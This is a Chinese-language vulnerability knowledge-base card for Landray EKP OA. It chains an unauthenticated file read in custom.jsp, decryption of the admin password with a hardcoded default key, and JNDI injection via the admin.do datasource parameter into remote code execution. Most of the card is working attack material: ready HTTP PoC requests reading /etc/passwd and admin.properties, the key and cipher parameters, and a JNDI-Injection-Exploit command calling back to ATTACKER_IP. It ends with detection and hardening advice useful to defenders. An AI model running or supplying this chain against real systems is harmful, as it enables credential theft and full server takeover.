---
id: web-java-component-landray-ekp-varkind-custom-file-read-admin-password-ssrf-jndi-rce
title: 蓝凌 EKP custom.jsp varkind 未授权任意文件读取：读 admin.properties + 默认密钥解密管理员口令，登录后台后 admin.do datasource 参数 SSRF/JNDI 命令执行
type: scenario
domain: web
path: web/java/component
technique: landray-ekp-varkind-file-read-admin-password-ssrf-jndi
tags:
- java
- landray
- ekp
- oa
- file-read
- lfi
- credential
- default-key
- ssrf
- jndi
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V892
  verified_at: '2026-11-17T06:27:25+08:00'
  notes: 已对照原文全文与9张图片核对：POST /sys/ui/extend/varkind/custom.jsp 的 var={"body":{"file":"file:///etc/passwd"}} 返回 passwd（图01）、file=/WEB-INF/KmssConfig/admin.properties 返回 password 密文（图02）、POC 源码/运行输出（图03/04）、DES 解密工具参数 ECB/ZeroPadding/无偏移/kmssAdminkey/Base64（图05）、/admin.do 管理员登录页（图06）、/admin.do?method=config 连接类型 JDBC/JNDI（图07）、JNDI-Injection-Exploit 监听 1099/1389/8180 与 -C ping dnslog 链接（图08）、带 Cookie POST method=config&datasource=rmi://...:1099/zosci3 后 DNSLog 出现 b50dpx.dnslog.cn 解析记录（图09，说明远程类已加载并执行了 ping 命令，属原文实测的命令执行旁证），均与卡片一致。原文一处 /amdin.do 误写卡片已注明。原文未给具体版本号，卡片未设 affected_versions，正确。dedup：同组件另三张 landray 卡为不同端点/不同链，非重复。未验证点：未获取实际系统复测；JDK 高版本 trustURLCodebase 关闭场景原文未涉及。
url: /docs/web/java/component/web-java-component-landray-ekp-varkind-custom-file-read-admin-password-ssrf-jndi-rce/
draft: false
kb_aliases:
- 蓝凌 EKP 任意文件读取
- landray custom.jsp 文件读取
- varkind custom.jsp
- KmssConfig admin.properties 解密
- kmssAdminkey 默认密钥
- 蓝凌 EKP SSRF JNDI
- admin.do datasource rmi
---

## 一句话结论

蓝凌 EKP（Landray EKP）的 `/sys/ui/extend/varkind/custom.jsp` 接收 POST 参数 `var`（JSON），其中 `body.file` 会被当作文件路径/URL 直接读取且无鉴权、无路径校验：传入 `file:///etc/passwd` 可读系统文件，传入 `/WEB-INF/KmssConfig/admin.properties` 可读到管理员的加密口令；该口令使用默认密钥 `kmssAdminkey`（ECB 模式、ZeroPadding 填充）加密，解密后即可登录 `/admin.do` 后台；登录后系统配置的数据库连接类型支持 JDBC/JNDI，向 `/admin.do` 提交 `method=config&datasource=rmi://攻击者IP:1099/<name>` 即由服务端发起 JNDI lookup（SSRF），配合 JNDI-Injection-Exploit 可远程命令执行。整条链无需任何初始凭据即可从外网到 RCE。

## 原理

- **任意文件读取**：`custom.jsp` 解析 `var` 参数（JSON）后取 `body.file`，交给文件/URL 读取 API（如 `new URL(...).openConnection()` 或文件流）读取并把内容回显。`file://` 协议与绝对路径都未做限制，因此 `var={"body":{"file":"file:///etc/passwd"}}` 读系统文件、`var={"body":{"file":"/WEB-INF/KmssConfig/admin.properties"}}` 读 Web 目录内配置文件。该端点出现在匿名放行路径中（与蓝凌 OA 其他 `/sys/ui/extend/` 前端工具一致），请求无需登录。
- **管理员口令可逆加密**：`admin.properties` 中 `password` 字段为可逆的对称加密口令（原文给出的解密参数：模式 ECB、填充 ZeroPadding、无偏移量、默认密钥 `kmssAdminkey`，密文 Base64 编码）。厂商使用固定默认密钥，且所有使用默认配置的安装共用该密钥，因此只要拿到配置文件即可离线还原明文密码。
- **后台 SSRF → JNDI**：`/admin.do?method=config` 的「数据库配置」支持连接类型 JDBC 或 JNDI；提交时 `datasource` 参数被服务端用于 JNDI 连接（`InitialContext.lookup` 一类调用）。把值设为攻击者控制的 `rmi://`/`ldap://` 地址，服务端会主动回连攻击者的 JNDI 服务，加载其返回的 Reference/远程类（低版本 JDK 默认允许远程 codebase），类初始化/工厂实例化过程即可执行任意代码。该功能位于管理员后台，原文强调没有管理员密码即使有 SSRF 也打不通（默认安装路径被改时也可能读不到配置），所以「文件读取 → 默认密钥解密 → 登录后台」是前半条链的必要步骤。
- **为什么默认密钥致命**：口令加密的安全性完全依赖密钥保密；密钥硬编码且全量默认安装相同，等于把口令保护降级为 Base64 混淆。

## 触发条件

- 目标为蓝凌 EKP 办公系统（原文未给出具体版本号，不臆测版本区间）。
- `/sys/ui/extend/varkind/custom.jsp` 可从攻击者网络访问且未做鉴权/路径限制。
- `/WEB-INF/KmssConfig/admin.properties` 存在且 `password` 使用默认密钥 `kmssAdminkey` 加密（改过密钥则解密失败）。
- `/admin.do` 管理后台可达；管理员账号使用该口令（或可解密出可用口令）。
- SSRF/JNDI 阶段：已取得后台有效 Cookie；服务器可出网访问攻击者的 RMI/LDAP 监听端口；JDK 版本允许 JNDI 远程加载（JDK 8u191+ 等默认关闭 trustURLCodebase 时需借本地 gadget，如 Tomcat 8+/Spring Boot 环境）。
- 原文环境为 Linux（读取 `/etc/passwd`、`/WEB-INF/...`）。

## 利用步骤

1. 验证任意文件读取：`POST /sys/ui/extend/varkind/custom.jsp`，body 为 `var={"body":{"file":"file:///etc/passwd"}}`，响应返回 passwd 内容。
2. 读取管理员配置：把 file 改为 `/WEB-INF/KmssConfig/admin.properties`，得到类似 `password = <Base64 密文>` 的配置；同文件还可能含用户名等其他线索。
3. 解密口令：Base64 解码密文，用密钥 `kmssAdminkey`、模式 ECB、填充 ZeroPadding 解密（ECB 无需偏移量），得到明文管理员密码。
4. 登录后台：访问 `/admin.do`（原文有一处误写为 `/amdin.do`，以 `/admin.do` 为准），输入管理员账号与解密出的密码、验证码，取得后台会话 Cookie。
5. 起 JNDI 服务：`java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -C "ping <dnslog域名>" -A <攻击者IP>`，工具监听 1099/1389/8180 等端口并输出多个 `rmi://`/`ldap://` 链接；先用 dnslog 验证反连。
6. 触发 JNDI：带后台 Cookie `POST /admin.do`，body 为 `method=config&datasource=rmi://<攻击者IP>:1099/<工具给出的路径>`（或 ldap 链接）；服务端 lookup 时回连攻击者，dnslog 出现解析记录即通；把 `-C` 换成实际命令即可执行（高版本 JDK 选择对应 trustURLCodebase 的链接或用本地 gadget payload）。
7. 授权测试结束后恢复配置、清理 JNDI 服务与日志。

## PoC

```http
POST /sys/ui/extend/varkind/custom.jsp HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 42

var={"body":{"file":"file:///etc/passwd"}}
```

```http
POST /sys/ui/extend/varkind/custom.jsp HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 60

var={"body":{"file":"/WEB-INF/KmssConfig/admin.properties"}}
```

```text
# admin.properties 中 password 解密参数（原文）
模式：ECB；填充：ZeroPadding；偏移量：ECB 不需要；密钥：kmssAdminkey；密文编码：Base64
```

```http
POST /admin.do HTTP/1.1
Host: target
Cookie: <登录 /admin.do 后取得的会话 Cookie>
Content-Type: application/x-www-form-urlencoded
Content-Length: 68

method=config&datasource=rmi://ATTACKER_IP:1099/<JNDI-Injection-Exploit 生成的路径>
```

```bash
java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -C "ping b50dpx.dnslog.cn" -A ATTACKER_IP
```

## 变体与关联

- 同组件其他已知漏洞：[[web-java-component-landray-ekp-redirectservlet-uiext-unauth-file-read]]（RedirectServlet `/ui-ext/**` 未授权文件读取，可配合本卡读取配置）、[[web-java-component-landray-ekp-dataxml-sbean-beanshell-rce]]、[[web-java-component-landray-ekp-sysuicomponent-replaceextend-directory-copy]]。
- OA/中间件配置文件口令收割清单见 [[pentest-lateral-movement-oa-config-file-credential-harvest]]；本卡的差异是口令为固定默认密钥可逆加密，需按厂商参数解密。
- JNDI 注入原理与高版本绕过见 [[web/java/deserialization/jndi]] 目录（如 trustURLCodebase 关闭后的本地 factory/gadget 利用）；SSRF 通用技巧见 [[web/generic/ssrf]]。
- 变体：datasource 使用 `ldap://` 触发；若后台配置页对协议有限制，可尝试其他 JNDI 可控参数或数据源驱动连接串注入（JDBC URL 攻击面）。
- 变体：若管理员改过 kmssAdminkey，则文件读取仍可读其他敏感文件（数据库配置、会话、密钥库），转其他利用面。

## 检测与防御

- 防御：升级到厂商修复版本；对 `/sys/ui/extend/varkind/custom.jsp` 增加鉴权与路径/协议白名单，禁止 `file://`、绝对路径与 `..`。
- 防御：修改默认密钥 `kmssAdminkey`，管理员口令使用强密码并定期轮换；`admin.properties` 与配置目录收紧文件权限；后台限制来源 IP、启用多因素。
- 防御：限制服务器出网（RMI 1099、LDAP 1389、JNDI 回连），JVM 设置 `-Dcom.sun.jndi.ldap.object.trustURLCodebase=false`、`-Dcom.sun.jndi.rmi.object.trustURLCodebase=false`，升级 JDK；系统配置的数据源参数做协议与主机白名单校验。
- 检测：访问日志出现 `custom.jsp` 且 body 含 `var=`、`file://`、`/WEB-INF`、`../`；随后 `/admin.do` 登录与 `method=config&datasource=rmi://|ldap://` 请求；服务器向外部 1099/1389 端口的出站连接与异常 DNS 查询；JNDI lookup 相关报错。
- 响应：轮换管理员密码与相关密钥，排查 webshell/内存马，审计配置变更。
